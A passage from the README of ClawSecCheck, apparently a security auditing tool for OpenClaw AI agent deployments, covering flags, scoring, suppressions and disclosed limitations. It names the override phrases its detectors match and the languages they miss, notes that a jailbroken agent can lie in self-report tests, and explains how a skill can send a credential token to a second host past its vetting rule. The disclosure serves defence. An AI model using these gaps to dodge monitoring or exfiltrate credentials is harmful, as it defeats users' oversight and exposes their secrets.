  ratio printed under the table - counting it would inflate the ungraded share with rows that
  were never an audit in the first place.

  A run whose check did not complete all five layers has **no grade**, so its row records no
  score and no letter - it appears in the table as `no grade`, and carries no arrow, because a
  flat arrow would claim the score was unchanged when there is no score to compare. Those rows
  are still shown in order, and a line under the table says how many of the runs have none.
  Arrows on graded rows compare each run to the previous *graded* run, skipping over the gaps.
  A version of this tool older than 4.0 silently omits such rows from its own `--trend` rather
  than showing them; the rows themselves are intact and re-appear on a current build.

  **The arrow on a GRADED row is itself a claim, not just decoration on its score and
  letter - a claim that the run being compared against is the same subject.** It renders
  **blank** - no glyph at all, never the flat one - in two cases: the first graded row in the
  store, which has no predecessor to claim anything against; and any later graded row whose
  predecessor does not pass the same comparability gate the pass-rate footnote below already
  used - a different agent `home`, a different build of this tool, a different set of checks,
  a `test`/`dev`-tagged predecessor, or a predecessor recorded before this gate existed at all
  (it carries no subject info to compare, which counts as **not** comparable rather than as
  agreement - the identical "presence before equality" rule the footnote applies). A store
  holding only such legacy rows renders every arrow blank; a line under the table names the
  count once and says plainly that this self-heals - the arrow returns on its own, with no
  rewrite of what is already on disk, as soon as two comparable graded runs land back to back.
  No new symbol was added for this: the existing arrow set (<code>&#x25B2;&#x25BC;·</code> / `^v=`) is unchanged, and
  the fix withholds the character rather than inventing a different one.

  The arrow answers "did the **letter** move", and an open FAIL pins the score at a floor -
  so it can read flat across a run that got materially worse, on a pair the arrow itself
  already considers comparable. Each graded row therefore also records the **uncapped
  pass-rate**, the check set behind it and the build that produced it, and any row where that
  figure FELL is marked `(pass-rate fell 92 -> 74)`, whether or not the letter moved with it,
  with a line under the table saying what it means. Which line depends on the score's own
  direction: a run that kept or raised its score is the case the mark exists for, and is
  explained as a score pinned at a cap by an open FAIL; a run whose score fell too is counted
  separately and simply told that both measures fell, because the pinned-score wording would
  contradict the down arrow on that row's own line. Only a fall is ever stated: the figure is
  a rounded percentage, so a small real regression can leave it standing still, and "pass-rate
  unchanged" would be the same false reassurance one step down. This footnote uses the
  identical comparability gate the arrow itself now does, so a pair the arrow already left
  blank is, separately, also counted here as "not compared" rather than guessed at. Rows
  recorded before this existed simply say so once and stop as soon as two comparable runs are
  on file.
- **`--percentile`** compares your score against a bundled offline reference profile - no network,
  no telemetry. A run with no score is never ranked on its own number: it names the layers still to
  close, then ranks your most recent *complete* check from local history instead, labelled with
  that check's own date and explicitly not attributed to this run. If no complete check has ever
  been recorded, it says so and names the invocation that produces one. It never estimates a
  position for an incomplete run.
- **`--verbose` / `--debug` / `--log PATH`** activate structured local logging. Config values
  that may hold secrets are redacted before being written. `--verbose`/`--debug` set what
  reaches the **console** (stderr); `--log PATH` writes to a **file** and raises the file's
  level to INFO on its own, so you never get an empty log for asking for one - it does not
  make the console chattier. Nothing is written anywhere without `--log`. A `--log` path
  that cannot be opened (missing directory, no permission) gets one line on stderr naming the
  path and the reason; the audit carries on without the file and its exit code is unchanged.
- **`--yes`** skips the confirmation prompt for `--purge` and `--apply-ignore-proposals`, the
  only two commands that have one. Pass it with anything else and the run says so on stderr
  rather than accepting it silently - a script that thinks it disabled a gate it never
  reached is exactly the failure that note exists to prevent.
- **`--exhaustive`** raises the trajectory-file / log-sink / per-line scan caps a normal run
  keeps small for speed: every trajectory file instead of the most recent 60, a 16x larger
  per-sink byte cap (2 MiB to 32 MiB), and a log/transcript-sink **byte** budget raised only
  modestly (9 MiB to 12 MiB) - the size is not where the gain is; what changed is that this
  budget, not the wall clock, now decides the set. Like the default path it is chosen up front
  from each sink's age and size, so two `--exhaustive` runs over an unchanged corpus scan the
  same sinks (raised, not removed - a sink still left out is disclosed, not
  silently dropped); plus the full byte range of an over-length log line (via overlapping
  windows) instead of only its head and tail. It applies
  to B164/B180, which run on **every** audit, so it has effect with or without `--full`. The
  per-check and whole-audit wall-clock budgets are raised in the same step (120 s per check and
  900 s for the whole audit, against 60 s and 150 s for a plain run), so a bigger scan cannot
  degrade a check into a capped `UNKNOWN`. That makes `--exhaustive` the way to a complete run
  on a very large fleet, where a plain run can reach its 150 s whole-audit budget and mark the
  checks it did not reach `UNKNOWN` (a plain message in the finding names this flag). Slower, and
  it still does not guarantee the whole corpus on a large fleet - a normal run already
  discloses exactly what it skipped, and `--exhaustive` states its own coverage the same way
  when it, too, has to leave sinks out; it narrows that gap substantially rather than closing
  it outright.
- **`--no-deptree`** skips the OpenClaw dependency-tree walk that feeds **B349** (a package in
  `node_modules` whose install-time target - a lifecycle hook, or a `binding.gyp`
  command-expansion or build step - carries a code-execution signal). The walk is on by default, read-only
  and offline, but it traverses the whole installed tree and reads outside your OpenClaw home
  (see "Full read scope" above), so this is the escape hatch on a very large tree or when you
  want the run confined. `--no-host` and `--no-sockets` skip host-monitor detection and the
  listening-socket scan the same way, and `--no-native` skips the built-in native audit.
  `--no-dist` skips reading the installed OpenClaw package's own version (which B33 judges instead
  of the config stamp `meta.lastTouchedVersion` on this machine's own OpenClaw home, and which C4
  corroborates against the stamp to surface a version rollback; with the flag the stamp decides
  B33) - also a read-only `PATH` lookup, no subprocess.

## Uninstall / cleanup

Everything ClawSecCheck ever writes lives under `~/.clawseccheck/` (score history, monitor
state/events, the coverage-freshness ledger, the `--watch` heartbeat) - nothing is scattered
elsewhere and nothing is ever uploaded. To remove that local store:

```bash
clawseccheck --purge          # lists the files, asks for confirmation, then deletes them
clawseccheck --purge --yes    # skip the prompt (for scripted uninstall)
```

`--purge` only ever touches its own known files: the nine store files (`history.jsonl`,
`events.jsonl`, `state.json`, `coverage.json`, `runs.jsonl`, `sbom_runs.jsonl`, `incidents.jsonl`,
`watch_heartbeat.json`, `watch.lock` - the last five are `--save-run`'s, `--save-sbom-run`'s,
`--incident-open`'s and `--watch`'s opt-in files, present only if you ever used them; the
heartbeat holds the watcher's pid and your home path, and `watch.lock` is an empty lock file)
**and** the five default-named report outputs
(`openclaw-security-badge.svg`, `openclaw-security-report.html`, `openclaw-security-report.sarif`,
`openclaw-security-report.pdf`, and `report.pdf`, which is what a bare `--pdf` writes into the
store directory), plus each one's lock sidecars - never a directory glob or
recursive delete. That means if you save a report with `--pdf`/`--html`/`--sarif`/`--badge`
under this same store directory using ClawSecCheck's own default filename, `--purge` deletes it
too; anything else - including one of those same reports saved under a different name, or
outside `~/.clawseccheck/` - is untouched. A bare `--pdf` that lands in OpenClaw's own
attachment directory (`<home>/media/outbound/clawseccheck-report.pdf`) lives inside your
OpenClaw home, not the store, so `--purge` does not touch it. `--purge` also does not stop a
running `--watch`: stop that first, because it rewrites its heartbeat every 30 seconds. It exits without deleting anything if you answer no
(or there's nothing to purge), and reports the count of files removed on success. Removing the
`clawseccheck` package/skill itself is a separate, normal uninstall step (e.g.
`pip uninstall clawseccheck` or removing the skill directory) - `--purge` only clears the local
data store.

That fixed name list is deliberate (never a glob), but it means a stray `.<name>.<random>.tmp`
sidecar - left behind only if the process is killed (e.g. `SIGKILL`) between writing the temp file
and the atomic rename that replaces the real one - is not on it and is not removed by
`--purge`. It is inert (never read back by anything) and rare; `rm ~/.clawseccheck/.*.tmp` clears
it by hand if you ever see one.

## Baseline (accepting findings)

Reviewed a finding and decided it's acceptable? Add it to `~/.openclaw/.clawseccheckignore` -
one entry per line, either a check id (`B14`) or a finding fingerprint (`B14:ab12cd34`, shown
with `--show-suppressed`). Suppressed findings drop out of the **score**, the **report**, and
**monitor** alerts - so re-runs and `--monitor` stop nagging about things you've accepted.

A trailing `#` comment is optional free text, but may also carry machine-parsed `author=`,
`date=`, and `expires=` fields (any order, values with no embedded spaces) - `--show-suppressed`
prints them next to the entry they belong to, and an entry with no such fields is marked
`[unattributed]`. `expires=YYYY-MM-DD` auto-expires the suppression: once that date has passed,
the entry stops suppressing (the finding reports normally again) and `--show-suppressed` lists
it separately under "expired ignore(s) no longer applied" rather than as a dead entry.

**One exception, by design:** a score-capping CRITICAL/HIGH FAIL (or a sensitive id) still
appears in the report even if suppressed, and still counts - it stays in
`fail_counts_by_severity`, which is the same predicate `--exit-code` gates on, so a
`.clawseccheckignore` line cannot silently turn a CI gate green. Instead of silence you get a
`WARNING:` line naming the id; that is the tool working, not the ignore file failing. The same
line is printed by the text report, the `--dashboard` card (and `--dashboard --full`), the
`--dashboard-findings` block, `--html` and `--pdf` (the card shows at most three, then a
"+N more" line; the finding's own card stays out of those views), and the "Most urgent" headline
names it too. Ordinary findings below that bar do go quiet. Run `--show-suppressed` to see every
entry, which ones actually matched this run, which match nothing any more, and which have
expired.

```text
# ~/.openclaw/.clawseccheckignore
B14            # accept the egress-surface advisory
B12:1a2b3c4d   # author=dave date=2026-09-10 expires=2026-12-10 accept one specific local-model finding
```

## Scoring

**A letter grade is issued only when all five audit layers ran** - static config, the
installed-skill/plugin sweep, the log/trajectory scan, the agent's own self-report, and a
live behaviour test (see [The three modes](#the-three-modes) above). Short of that no
security score or grade is printed (the text report may still print a `Tamper posture: N/100`
line - the sub-score of one defence, labelled as not the run's verdict): the report leads with
the most urgent finding, in words, followed by
a mandatory line naming which layers did not run, e.g. `No grade yet - 3 of 5 layers did
not run: installed skills and plugins (not reached), agent self-report (not
submitted), live behaviour test (not submitted).` A bare `clawseccheck` run is always in
this state; `--full` closes the installed-sweep and log-scan gaps (down to "2 of 5") but
still needs `--ask`/`--attest` and a submitted live-test verdict - typically fed back via
`--judged-bundle` - before a grade is possible. `--full --fast` widens the gap back out to
"4 of 5" (it also skips the plugin/skill sweep and the log scan); a layer the run's own
flags turned off reports `skipped by this run's flags`, a layer whose evidence you simply
did not hand in reports `not submitted`, and a layer that cannot exist on this box (no live
agent to ask) reports `not available here` - different facts about how much the report is
worth, worded differently on purpose. The last two are kept apart deliberately (B-603): only
one of them is something you can fix.

Two different lines can appear near the grade, and they answer different questions:

- **`missing_layers`** (the "N of 5 layers did not run" line above) means a layer never
  ran at all this invocation.
- **A `Not fully covered: ...` line** means a layer DID run and is disclosing, honestly,
  what it still didn't reach within its own budget (e.g. `Not fully covered: 79 of 132
  log sinks not read`) - a log scan is budget-bounded by construction. A **graded** run
  (all five ran) can still carry a `Not fully covered:` line: "all five ran" means all
  five were attempted and each declared its own gaps, not that each one read everything
  that exists.

When a grade IS issued, it is a weighted pass-rate (CRITICAL=10, HIGH=6, MEDIUM=3, LOW=1).
**Honesty hard-caps:** an open FAIL caps the score by its severity - CRITICAL at 49, HIGH
at 79, MEDIUM at 89, LOW at 94 - so you can never show an "A" with a critical hole. Grades:
A 90+ · B 80-89 · C 70-79 · D 50-69 · F <50. Further caps fire with **no FAIL finding at
all** (a crashed or timed-out check, or a corroborated runtime signal) - see [FAQ.md -
"Why is my grade F?"](FAQ.md#why-is-my-grade-f) for the complete table. An absent or
unreadable `openclaw.json` is a different case: it withholds the letter entirely rather
than capping it - see [FAQ.md - "Why is there no grade at all?"](FAQ.md#why-is-there-no-grade-at-all).

The shareable card follows the same rule: on a graded run it shows **only the grade +
score + trifecta ratio - never the findings** (sharing must not hand attackers your map);
short of a grade it shows the same honest substitute instead - e.g. `OpenClaw Security: no
grade yet (2/5 layers ran)` - still with the trifecta ratio, still never the findings.

## Public API & stability

The public contract below has been frozen since **1.0.0**. The breaking changes it anticipated
shipped in **2.0.0** (English-only output) and **3.0.0**; breaking any item below still requires
a major bump (SemVer). The freeze was cut after the attestation layer settled, an adversarial
review, and four field runs whose every finding was fixed or deliberately documented - with zero
hard false positives on real configs.

**Frozen contract (breaking these -> major bump):**

- **CLI flags** and their documented meaning (`--json`, `--sarif`, `--card`, `--monitor`,
  `--fail-on`, `--exit-code`, ...).
- **`--json` schema:** top-level `score`, `grade`, `capped`, `raw_score`, `trifecta`,
  `findings[]`, `next_actions[]`; each finding's `id`, `title`, `severity`, `status`, `detail`,
  `fix`, `framework`, `confidence`, `evidence`. `score`/`grade`/`raw_score` are `null` on an
  ungraded run; `capped`/`cap_severity` still report whether a cap condition exists, because
  "an open CRITICAL is present" is a fact about the findings, not about the grade that run
  did not issue - see [Scoring](#scoring).
- **SARIF 2.1.0 output** shape (rule ids = check ids; `properties.confidence` + `.evidence`).
- **Public Python API:** `clawseccheck.audit(...) -> (ctx, findings, ScoreResult)` and the
  `Finding` field names.
- **Check IDs** (full generated catalog in [`CHECKS.md`](CHECKS.md)): an id, once shipped, keeps its meaning.
- **Status / confidence vocabularies:** `PASS|WARN|FAIL|UNKNOWN`, `HIGH|MEDIUM|LOW|ATTESTED`.
- **Scoring bands:** A 90+ · B 80-89 · C 70-79 · D 50-69 · F <50; `UNKNOWN` never scores; advisory
  checks (`scored=False`) never move the grade.

**Explicitly experimental (may change without a major bump, by design):**

- The **attestation layer**: the `clawseccheck-attest/1` self-report schema (note the `/1` - it is
  explicitly versioned to evolve), the `--ask`/`--attest` flow, the verb->blast-radius
  taxonomy, and the declared-vs-effective cross-check. The `ATTESTED` confidence tier exists to
  mark exactly this: a self-report is weaker than a config fact, advisory, and never overrides
  one. Freezing the newest surface now would over-commit, so it stays flexible under this label
  until it has had broader real-world use.

## Honest limitations

- **Heuristic local audit, not a formal proof of safety.** ClawSecCheck inspects
  configuration text and known patterns; it cannot reason about all possible runtime
  behaviours or formally verify your agent's security properties.
- **A clean report / grade-A means "no known attack pattern matched" - not "safe."**
  External benchmarks (SkillTrustBench, OASB) found detection precision very high (few
  false alarms - 1 false-positive in 3880 benign OASB samples) but malicious-sample
  *recall* is the measured weak point: between 0.09 (OASB, per-skill FAIL-only) and 0.41
  (SkillTrustBench, malicious-class recall). Most misses were attacks *described in prose*
  rather than shipped as code - a blind spot dedicated detectors have since started closing,
  though the fix hasn't been re-measured against the same benchmark yet. Detection patterns
  are English-word literals plus a hand-authored override table covering Chinese, Russian,
  Japanese and Korean for four families only (B64's blanket "ignore previous
  instructions"-style override, developer-mode, "no longer bound" and reveal-the-system-prompt
  phrasings), plus a narrow Russian bare-secrecy phrase list in B63 that reaches WARN at most.
  B63 (Chinese/Japanese/Korean), B66, B156 and B160 remain English-only, and every other
  script and language, Arabic included, is not covered, so a PASS on non-English/non-covered
  content proves nothing
  about it. A PASS tells you what the scanner recognized, not that nothing is wrong.
- **Does not replace runtime red-teaming.** Static configuration analysis is a starting
  point, not a substitute for adversarial testing against a running agent.
- **Does not mine what your agent has already logged, by default.** The default report
  scores your *configuration*; it doesn't check whether a trifecta is already sitting in
  your OpenClaw trajectory sidecar. `--behavioral` (proven-by-log verb-sequence trifecta /
  outcome anomaly / capability drift, plus a runtime-block / evasive-tool-name / trajectory-
  divergence signal read from OpenClaw's own `audit_events` table) and `--analyze-trajectory`
  (skill-indicator correlation against real tool-call arguments) are the two modes that do -
  the default report's scope note now points at both, alongside the live-test modes below.
- **The active self-tests and attestation are a self-report protocol, not an
  independently-verified check - with one narrow, partial exception.** `--redteam` /
  `--dryrun` / `--self-test` emit deterministic test material for your agent to run and
  grade, and `--ask` / `--attest` ask your agent to declare its own capabilities - because
  the tool stays local and makes no network calls (it cannot spin up and observe an
  independent agent process). An already-compromised or jailbroken agent could therefore
  report `RESISTANT` or a benign capability set dishonestly, and for `--redteam`/`--dryrun`/
  `--attest` there is still no local artifact that could contradict a dishonest self-report
  at all. **`--canary`/`--multiturn` now get partial corroboration:** `--analyze-trajectory`
  cross-checks a claimed run against your OpenClaw trajectory log, in two legs of very
  different strength. The "did it run" leg is solid - it looks for ClawSecCheck's own
  namespaced token in a submitted prompt, which is hard to false-positive since that
  namespace is ours alone. The "was the verdict honest" leg is best-effort only - it looks
  for the same token in the agent's own reply, excluding the (common) case where the agent
  simply *showed you the render* rather than complying with it, but a sufficiently evasive
  reply can still slip past that exclusion, so this leg never fails anything and stays
  outside the A-F score. Neither leg makes the tool render a RESISTANT/VULNERABLE verdict
  itself - that is still spoken by the host LLM in chat - and the coverage ledger these
  flags write to still only attests that the flag was invoked, never that the test executed
  or what it concluded. Treat every one of these results as the subject grading its own
  homework, now partially corroborated against the observable trajectory log where noted
  above - not as independent proof.
- **May produce false positives and false negatives.** Evidence-gating keeps noise low,
  but heuristics can miss novel attack patterns and can misread edge-case configurations.
- **Read scope is bounded:** config, bootstrap markdown, installed-skill text, OpenClaw log
  files, agent session logs, the cron job store, the two global OpenClaw dotenv files,
  OpenClaw-related systemd user-unit environment lines, host OS recon (security-tool paths,
  a few firewall config files, proxy env-var names, and on Windows read-only registry
  queries), the host's listening TCP sockets (`/proc/net/tcp` and `/proc/net/tcp6` plus a
  `/proc/*/fd` walk - `--no-sockets` to skip), the installed OpenClaw npm dependency tree
  (`node_modules` manifests, `binding.gyp` build configs, and the in-package install-time
  targets they name - outside the OpenClaw home, `--no-deptree` to skip), the ClawHub CLI's
  own token-store path (outside the OpenClaw home, for the B182 credential-hygiene check),
  and credential-store path presence elsewhere - not an exhaustive scan of your filesystem,
  and credential-store *contents* are never read. `collector.py`'s `LIMIT_DOMAIN_*` constants
  name the collector's own read domains in full; the socket scan and the dependency-tree walk
  sit outside them, in the separate read-only modules `sockets.py` and `deptree.py`.
  JSON nested deeper than the reader follows (200 levels for state files; 64 levels for
  scanned third-party documents, tool-call lines and the cron job store) is read as
  damaged or only partly. The check that depends on it answers UNKNOWN or CAUTION instead of
  a clean result, and the run's notes list what was not read in full.
- **UNKNOWN is not PASS.** Unreadable files or unparseable configs are reported as
  UNKNOWN and excluded from the score, never silently marked safe.
- **Vetting the scanner itself** (`--vet`, `--vet-skill` or `--advise` pointed at a folder that
  has ClawSecCheck's own-source layout) reports `CAUTION` / **NOT SCANNED** and exits `1`. A
  security tool necessarily ships attack signatures as data, so the scanner does not scan its
  own source - and that also means a match is **not proof** the folder is the genuine
  scanner. The layout is recognised by content (three engine definitions under
  `clawseccheck/checks/`), and anyone can write those three definitions, or symlink a directory
  that has them: such a folder is skipped whole, payload included. The match is bounded, in
  the safe direction: an engine folder with more than 32 `*.py` files, more than 8 MB of
  `*.py` files that are each under 2 MB (a file over 2 MB is skipped whole and does not count
  toward the 8 MB), or any entry that is not a regular file is not matched and is scanned
  like any other folder. The bounds limit files, bytes and entry types, not parse time: a
  deliberately dense folder that fits every bound can still cost minutes of CPU on Python
  3.12. This is an accepted, documented limit of a static scanner, not something a smarter
  rule can close. What you get instead is an honest result: nothing in that folder was read,
  the verdict never clears it (`CAUTION`, exit `1`), and a match reached through a **symlink**
  (the folder itself, its `clawseccheck/` package, or an engine file) is a `WARN` that names
  the link. The genuine scanner reads `CAUTION` too - that is the price of not trusting the
  match. Only rely on it if it is the copy you installed from ClawHub or GitHub; if you did not
  expect a folder to be ClawSecCheck, treat it as suspicious and review it by hand.
  **In the audit** the same folder is skipped from the installed-skill content scan and listed
  as "not graded" with the note that a match is a content heuristic, not proof - it is
  informational (INFO) and does not change the score. **`--monitor`** raises no new-skill alert
  for such a folder, because it diffs the installed-skill list the discovery step produced and
  discovery skips it; the audit's note is where it stays visible. `--sbom` lists it under
  `self_excluded_skills` and reports `complete: false`.
- **`--vet-skill` can clear a second destination next to an in-cluster call.** To keep
  honest in-cluster helpers from failing, the credential-plus-network-sink rule explains
  away two narrow pairings: a Kubernetes service-account token read paired with a request
  to `kubernetes.default.svc`, and an `.npmrc` read paired with `registry.npmjs.org`. The
  scan decides "this call goes to the credential's own host" by finding that host in the
  call's text, so a skill that names the token path and then sends it with a second
  destination in the same command (the known host plus another host, a scheme-less host
  after the known one, a known host spelled inside another URL's query, or inside a shell
  variable's value) can still read `INSTALL`. A call whose only destination is another host
  is `DO-NOT-INSTALL`, as is a variable bound to another host. Making the rule strict enough
  to catch the crafted cases was tried and rejected: it turned ordinary shapes (the word
  `curl` in prose, a trailing `> file` or `2>&1`, a `;` inside a quoted header, a call whose
  URL sits on the next line) into false `DO-NOT-INSTALL` verdicts, and prose that runs on
  after a command reads the same as a second destination to a static scan. This is an
  accepted, documented limit. The clean result carries a "not assessed" note whenever this
  exemption applied; it never changes the verdict. Where the mitigation lives:
  `--vet-judge-packet` hands the skill to a judge, who can only escalate a finding, never
  clear one. If you did not write the skill, read any command that uses the token.

### B33, the known-vulnerable version gate: what it decides and where it stops

B33 compares an OpenClaw build with a maintained table of the advisories the vendor published
on the core `openclaw` npm package. These are the standing decisions behind its verdicts, each
pinned by a test, with the consequence for you.

- **Which version is judged.** On this machine's own OpenClaw home the installed build decides.
  On any other home, with `--no-dist`, or when no installed build can be read, the version the
  config records (`meta.lastTouchedVersion`) decides.
- **A stale recorded version still fails.** OpenClaw rewrites that field only when it saves
  its config, not when the package is upgraded, so after an upgrade it can lag by hours or days.
  Where the installed build does not decide (a copied backup, a run with `--no-dist`) the
  recorded version is the only evidence there is, so an affected one stays a FAIL, not a WARN.
  If it names a build you have already replaced, audit the live home, or let OpenClaw save its
  config once. A WARN on your own home means the installed build is patched but the recorded
  one is not.
- **Plugin packages and the iOS app are not tabulated.** Advisories on separately versioned
  plugin packages (for example `@openclaw/discord`) and on the iOS app are not in the table,
  and B33 reads no installed plugin version. A PASS means no table row applies to the core
  build - not that plugins or the app were checked. Every B33 result says so in its advice.
- **A pre-release reads as its release.** `2026.9.2-beta.1` is judged as `2026.9.2`, and a
  correction release `X-N` as `X`. So a beta of a patched build reads as patched (PASS) although
  the vendor orders it below that build, and a beta of an affected build fails. No such beta
  of a patched build is published today.
- **Extended-stable builds list only what is confirmed.** For the maintenance lines
  (patch 33 or later) only advisories confirmed still unfixed on that line are named. The rest
  are counted as "further published advisories" in the advice, in the FAIL and now also in the
  WARN that an affected recorded version produces beside a patched installed build.
- **The WARN names one command.** Its advice points to `openclaw --version`, which prints the
  installed build, and says to restart a gateway started before the upgrade. It does not name
  `openclaw gateway status`: that command exists, but what it prints with the gateway down was
  read, not run.
- **The rollback warning (C4) and B33 agree only on your own home.** When the installed build
  is older than the recorded one, C4 says B33 judges the installed version. That holds on this
  machine's own home; with `--no-dist` or on another home B33 judges the recorded version. C4's
  advice now says so.
- **A directory named `.openclaw-<name>` counts as this machine's home.** It is treated as a
  profile by its name and place alone, whether or not anything runs it as one. A backup copied
  to `~/.openclaw-backup` is therefore judged by the installed build: an affected recorded
  version shows as a WARN, not a FAIL, and a copy with no recorded version is judged on the
  installed build. To judge a backup by its own recorded version, point `--home` at a directory
  with another name or use `--no-dist`. A profile directory that is a symbolic link to a
  directory elsewhere is treated as another home.
- **A table row's title is documentation.** No output shows it.

**Found a false positive/negative or something confusing?** Open an issue at
<https://github.com/gl0di/clawseccheck/issues> with the output of `clawseccheck --json`
(it redacts secret *values* - only key names/paths appear) and your OpenClaw version. Do
not paste raw secrets.

## The OpenClaw ecosystem

ClawSecCheck is one skill in a fast-growing OpenClaw ecosystem - and that growth is exactly
why a local, read-only vetting tool exists. Browse more, but **vet before you trust**:

| | Resource | What it is |
|---|---|---|
| &#x1F99E; | **[ClawHub - clawseccheck](https://clawhub.ai/gl0di/skills/clawseccheck)** | This skill's page - install, current version, changelog |
| &#x1F4DA; | [awesome-openclaw-skills](https://github.com/VoltAgent/awesome-openclaw-skills) | 5,300+ community skills, organized by category |
| &#x1F916; | [awesome-openclaw-agents](https://github.com/mergisi/awesome-openclaw-agents) | Agent templates, real-world use cases & integrations |
| &#x1F6E1;&#xFE0F; | [OpenClaw gateway security docs](https://docs.openclaw.ai/gateway/security) | The platform's own hardening guide |

> &#x1F99E; **Before installing anything from these lists** (this skill included): read the source,
> vet it - `clawseccheck --vet <path>` - and pin a known release. The ClawHavoc wave proved
> that *"popular on a list"* is not the same as *"safe to run."*

## Tests

A security tool should be heavily tested - so it is: 1,200 test files and 42,583
tests, run in CI on **Linux (Python 3.12 and 3.14) and macOS (Python 3.12)** alongside `ruff`. Tests are **offline and
read-only** (no network, nothing written outside the test's temp dir); every check ships a
**clean fixture** (no finding) *and* a **bad fixture** (the finding fires) plus explicit
`UNKNOWN`-path coverage; and the release bar is **zero false-positive FAILs on real configs**.

```bash
python3 -m pytest -q       # full suite
ruff check .               # lint
```

The test suite and fixtures live in the [GitHub repo](https://github.com/gl0di/clawseccheck) -
they are not bundled in the installed skill package.
